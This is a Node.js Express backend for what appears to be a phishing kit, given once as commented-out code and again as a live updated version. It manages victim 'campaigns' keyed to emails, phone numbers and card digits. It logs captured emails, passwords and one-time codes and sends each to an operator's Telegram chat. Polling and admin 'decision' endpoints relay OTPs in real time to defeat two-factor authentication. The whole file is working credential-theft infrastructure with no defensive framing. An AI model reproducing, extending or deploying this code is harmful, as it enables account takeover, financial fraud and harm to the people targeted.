// const express = require('express');
// const cors = require('cors');
// const bodyParser = require('body-parser');
// const mongoose = require('mongoose');
// const { v4: uuidv4 } = require('uuid');
// const tgb = require('node-telegram-bot-api');
// const TelegramBot = tgb.default ? tgb.default : tgb;
// require('dotenv').config();

// const app = express();
// const PORT = process.env.PORT || 3000;

// app.use(cors());
// app.use(bodyParser.json());
// app.set('trust proxy', 1);

// // --- DATABASE MODELS ---
// const CampaignSchema = new mongoose.Schema({
//     id: String,
//     email: { type: String, default: 'Global Campaign' },
//     phoneNumber: { type: String, default: '' },
//     cardType: String,
//     last4: String,
//     createdAt: { type: Date, default: Date.now },
//     postOtpAction: { type: String, default: null }
// });

// const LogSchema = new mongoose.Schema({
//     id: String,
//     uid: String,
//     ip: String,
//     type: String,
//     data: Object,
//     targetName: String,
//     timestamp: Date,
//     status: { type: String, default: 'pending' }
// });

// const configSchema = new mongoose.Schema({
//     botToken: String,
//     chatId: String,
//     postOtpAction: { type: String, default: 'success' }
// });

// const campaignsModel = mongoose.model('Campaign', CampaignSchema);
// const logsModel = mongoose.model('Log', LogSchema);
// const configModel = mongoose.model('Config', configSchema);

// // --- HELPERS ---
// let bot = null;
// const escapeMarkdown = (text) => text ? text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&') : '';

// const initBot = async () => {
//     try {
//         const config = await configModel.findOne();
//         if (config && config.botToken) {
//             bot = new TelegramBot(config.botToken, { polling: false });
//             console.log('✅ Telegram Bot Initialized');
//         }
//         // Store chatId in memory too for quick access
//         if (config && config.chatId) {
//             process.env.TELEGRAM_CHAT_ID = config.chatId;
//         }
//     } catch (e) { console.error('Bot Init Exception:', e.message); }
// };

// mongoose.connect(process.env.DATABASE_URL)
//     .then(() => { console.log('✅ Connected to MongoDB'); initBot(); })
//     .catch(err => console.error('❌ MongoDB Error:', err));

// // --- ROUTES ---

// app.post('/api/admin/login', (req, res) => {
//     res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
// });

// app.get('/api/admin/config', async (req, res) => {
//     try {
//         const config = await configModel.findOne();
//         res.json(config || { postOtpAction: 'success' });
//     } catch (err) { res.status(500).json({ error: err.message }); }
// });

// app.post('/api/admin/config', async (req, res) => {
//     try {
//         await configModel.findOneAndUpdate({}, req.body, { upsert: true, new: true }).then(() => initBot());
//         res.json({ success: true });
//     } catch (err) { res.status(500).json({ error: err.message }); }
// });

// app.get('/api/admin/campaigns', async (req, res) => {
//     try {
//         const campaigns = await campaignsModel.find().sort({ createdAt: -1 });
//         res.json(campaigns);
//     } catch (err) { res.status(500).json({ error: err.message }); }
// });

// app.post('/api/admin/campaign', async (req, res) => {
//     try {
//         const { email, phoneNumber, cardType, last4 } = req.body;
//         const campaignEmail = email || `Mass Campaign ${Date.now().toString().slice(-4)}`;
//         const newCampaign = new campaignsModel({
//             id: uuidv4().substring(0, 8),
//             email: campaignEmail,
//             phoneNumber: phoneNumber || '',
//             cardType: cardType || '',
//             last4: last4 || ''
//         });
//         await newCampaign.save();
//         res.json({ success: true, id: newCampaign.id });
//     } catch (err) { res.status(500).json({ error: err.message }); }
// });

// app.delete('/api/admin/campaign/:id', async (req, res) => {
//     try {
//         await campaignsModel.deleteOne({ id: req.params.id });
//         res.json({ success: true });
//     } catch (err) { res.status(500).json({ error: err.message }); }
// });

// // 🔥 Admin Decision Endpoint (Critical for OTP)
// app.post('/api/admin/log/:logId/decision', async (req, res) => {
//     try {
//         const { logId } = req.params;
//         const { status } = req.body;
//         console.log(`⚡ Admin Decision: Log ${logId} -> ${status}`);
        
//         const result = await logsModel.updateOne({ id: logId }, { status: status });
        
//         if (result.modifiedCount > 0) {
//             console.log(`✅ Status updated successfully`);
//             res.json({ success: true });
//         } else {
//             console.log(`⚠️ No document found or no changes`);
//             res.json({ success: false, error: 'Doc not found' });
//         }
//     } catch (err) { 
//         console.error('❌ Decision Error:', err); 
//         res.status(500).json({ error: err.message }); 
//     }
// });

// app.get('/api/admin/logs', async (req, res) => {
//     try {
//         const logs = await logsModel.find().sort({ timestamp: -1 });
//         res.json(logs);
//     } catch (err) { res.status(500).json({ error: err.message }); }
// });

// // 🔥 TRACKING Endpoint (Fixed Telegram Message)
// app.post('/api/track/:uid', async (req, res) => {
//     try {
//         const realUid = req.params.uid;
//         const bodyData = req.body || {};
//         const { type, data } = bodyData;
        
//         let campaign = await campaignsModel.findOne({ id: realUid });
//         if (!campaign) {
//             campaign = new campaignsModel({ id: realUid });
//             await campaign.save();
//         }
        
//         const targetName = campaign?.email || 'User';
//         const uniqueEventId = Date.now().toString() + Math.random().toString().slice(2, 6);

//         const newLog = new logsModel({
//             id: uniqueEventId,
//             uid: realUid,
//             ip: req.ip || 'Unknown',
//             type: type || 'UNKNOWN',
//             data: data || {},
//             targetName: data?.email || targetName,
//             timestamp: new Date(),
//             status: 'pending'
//         });
//         await newLog.save();

//         // --- FIXED TELEGRAM ALERTS ---
//         const config = await configModel.findOne();
//         const chatId = config?.chatId || process.env.TELEGRAM_CHAT_ID;
        
//         if (bot && chatId) {
//             const safeEmail = escapeMarkdown(data?.email || targetName);
//             let msg = `🎯 Target: *${safeEmail}*\n` +
//                       `📡 IP: ${escapeMarkdown(req.ip || 'Unknown')}\n`;
            
//             // 🔥 FIXED: Check type FIRST before adding data
//             if (type === 'LOGIN_ATTEMPT') {
//                 msg += `🔐 **Login Captured**\n`;
//                 msg += `📧 Email: *${escapeMarkdown(data.email || 'N/A')}*\n`;
//                 msg += `🔑 Password: *${escapeMarkdown(data.password || 'N/A')}*\n`;
//                 msg += `🔢 Attempt #: *${data.attempt || '1'}*`;
//             } else if (type === 'OTP_VERIFY') {
//                 msg += `🔢 **OTP Captured**\n`;
//                 msg += `💠 Code: *${escapeMarkdown(data.code || 'N/A')}*`;
//             }
            
//             try {
//                 await bot.sendMessage(chatId, msg, { parse_mode: 'Markdown' });
//                 console.log('✅ Telegram message sent');
//             } catch (tgError) {
//                 console.error('❌ Telegram send error:', tgError);
//             }
//         } else {
//             console.log('⚠️ Bot or ChatID not configured');
//         }

//         res.json({ success: true, logId: uniqueEventId });
//     } catch (err) {
//         console.error('Track Error:', err);
//         res.status(500).json({ error: err.message });
//     }
// });

// // 🔥 POLLING Endpoint
// app.get('/api/target-otp/:logId', async (req, res) => {
//     try {
//         const log = await logsModel.findOne({ id: req.params.logId });
//         if (!log) return res.json({ status: 'pending' });
//         res.json({ status: log.status });
//     } catch (err) { res.status(500).json({ error: err.message }); }
// });

// app.listen(PORT, () => { console.log(`✅ Server running on PORT ${PORT}`); });



const express = require('express');
const cors = require('cors');
const bodyParser = require('body-parser');
const mongoose = require('mongoose');
const { v4: uuidv4 } = require('uuid');
const tgb = require('node-telegram-bot-api');
const TelegramBot = tgb.default ? tgb.default : tgb;
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(bodyParser.json());
app.set('trust proxy', 1);

// --- DATABASE MODELS ---
const CampaignSchema = new mongoose.Schema({
    id: String,
    email: { type: String, default: 'Global Campaign' },
    phoneNumber: { type: String, default: '' },
    cardType: String,
    last4: String,
    createdAt: { type: Date, default: Date.now },
    postOtpAction: { type: String, default: null }
});

const LogSchema = new mongoose.Schema({
    id: String,
    uid: String, // Linked to Campaign ID
    ip: String,
    type: String,
    data: Object,
    targetName: String,
    timestamp: Date,
    status: { type: String, default: 'pending' }
});

const configSchema = new mongoose.Schema({
    botToken: String,
    chatId: String,
    postOtpAction: { type: String, default: 'success' }
});

const campaignsModel = mongoose.model('Campaign', CampaignSchema);
const logsModel = mongoose.model('Log', LogSchema);
const configModel = mongoose.model('Config', configSchema);

// --- HELPERS ---
let bot = null;
const escapeMarkdown = (text) => text ? text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&') : '';

const initBot = async () => {
    try {
        const config = await configModel.findOne();
        if (config && config.botToken) {
            bot = new TelegramBot(config.botToken, { polling: false });
            console.log('✅ Telegram Bot Initialized');
        }
        if (config && config.chatId) {
            process.env.TELEGRAM_CHAT_ID = config.chatId;
        }
    } catch (e) { console.error('Bot Init Exception:', e.message); }
};

mongoose.connect(process.env.DATABASE_URL)
    .then(() => { console.log('✅ Connected to MongoDB'); initBot(); })
    .catch(err => console.error('❌ MongoDB Error:', err));

// --- ROUTES ---

app.post('/api/admin/login', (req, res) => {
    res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
});

app.get('/api/admin/config', async (req, res) => {
    try { const config = await configModel.findOne(); res.json(config || { postOtpAction: 'success' }); }
    catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/admin/config', async (req, res) => {
    try {
        await configModel.findOneAndUpdate({}, req.body, { upsert: true, new: true }).then(() => initBot());
        res.json({ success: true });
    } catch (err) { res.status(500).json({ error: err.message }); }
});

app.get('/api/admin/campaigns', async (req, res) => {
    try { const campaigns = await campaignsModel.find().sort({ createdAt: -1 }); res.json(campaigns); }
    catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/admin/campaign', async (req, res) => {
    try {
        const { email, phoneNumber, cardType, last4 } = req.body;
        const campaignEmail = email || `Mass Campaign ${Date.now().toString().slice(-4)}`;
        const newCampaign = new campaignsModel({ id: uuidv4().substring(0, 8), email: campaignEmail, phoneNumber: phoneNumber || '', cardType, last4 });
        await newCampaign.save();
        res.json({ success: true, id: newCampaign.id });
    } catch (err) { res.status(500).json({ error: err.message }); }
});

// 🔥 UPDATED: Delete Campaign + Associated Logs (Cascade Delete)
app.delete('/api/admin/campaign/:id', async (req, res) => {
    try {
        const campaignId = req.params.id;
        // 1. Delete logs with this UID
        await logsModel.deleteMany({ uid: campaignId });
        // 2. Delete the campaign
        await campaignsModel.deleteOne({ id: campaignId });
        console.log(`🗑️ Campaign ${campaignId} and all associated logs deleted.`);
        res.json({ success: true });
    } catch (err) { res.status(500).json({ error: err.message }); }
});

// 🔥 NEW: Delete Individual Log (Victim)
app.delete('/api/admin/log/:id', async (req, res) => {
    try {
        const logId = req.params.id;
        await logsModel.deleteOne({ id: logId });
        console.log(`🗑️ Log ${logId} deleted.`);
        res.json({ success: true });
    } catch (err) { res.status(500).json({ error: err.message }); }
});

// 🔥 Admin Decision Endpoint
app.post('/api/admin/log/:logId/decision', async (req, res) => {
    try {
        const { logId } = req.params;
        const { status } = req.body;
        const result = await logsModel.updateOne({ id: logId }, { status: status });
        if (result.modifiedCount > 0) res.json({ success: true });
        else res.json({ success: false, error: 'Doc not found' });
    } catch (err) { res.status(500).json({ error: err.message }); }
});

app.get('/api/admin/logs', async (req, res) => {
    try { const logs = await logsModel.find().sort({ timestamp: -1 }); res.json(logs); }
    catch (err) { res.status(500).json({ error: err.message }); }
});

// TRACKING Endpoint
app.post('/api/track/:uid', async (req, res) => {
    try {
        const realUid = req.params.uid;
        const bodyData = req.body || {};
        const { type, data } = bodyData;
        let campaign = await campaignsModel.findOne({ id: realUid });
        if (!campaign) { campaign = new campaignsModel({ id: realUid }); await campaign.save(); }
        
        const targetName = campaign?.email || 'User';
        const uniqueEventId = Date.now().toString() + Math.random().toString().slice(2, 6);

        const newLog = new logsModel({ id: uniqueEventId, uid: realUid, ip: req.ip || 'Unknown', type: type || 'UNKNOWN', data: data || {}, targetName: data?.email || targetName, timestamp: new Date(), status: 'pending' });
        await newLog.save();

        const config = await configModel.findOne();
        const chatId = config?.chatId || process.env.TELEGRAM_CHAT_ID;
        if (bot && chatId) {
            const safeEmail = escapeMarkdown(data?.email || targetName);
            let msg = `🎯 Target: *${safeEmail}*\n` + `📡 IP: ${escapeMarkdown(req.ip || 'Unknown')}\n`;
            
            if (type === 'LOGIN_ATTEMPT') {
                msg += `🔐 **Login Captured**\n` + `📧 Email: *${escapeMarkdown(data.email || 'N/A')}*\n` + `🔑 Password: *${escapeMarkdown(data.password || 'N/A')}*\n` + `🔢 Attempt #: *${data.attempt || '1'}*`;
            } else if (type === 'OTP_VERIFY') {
                msg += `🔢 **OTP Captured**\n` + `💠 Code: *${escapeMarkdown(data.code || 'N/A')}*`;
            }
            
            try { await bot.sendMessage(chatId, msg, { parse_mode: 'Markdown' }); }
            catch (tgError) { console.error('❌ Telegram send error:', tgError); }
        }

        res.json({ success: true, logId: uniqueEventId });
    } catch (err) { res.status(500).json({ error: err.message }); }
});

// POLLING Endpoint
app.get('/api/target-otp/:logId', async (req, res) => {
    try {
        const log = await logsModel.findOne({ id: req.params.logId });
        if (!log) return res.json({ status: 'pending' });
        res.json({ status: log.status });
    } catch (err) { res.status(500).json({ error: err.message }); }
});

app.listen(PORT, () => { console.log(`✅ Server running on PORT ${PORT}`); });
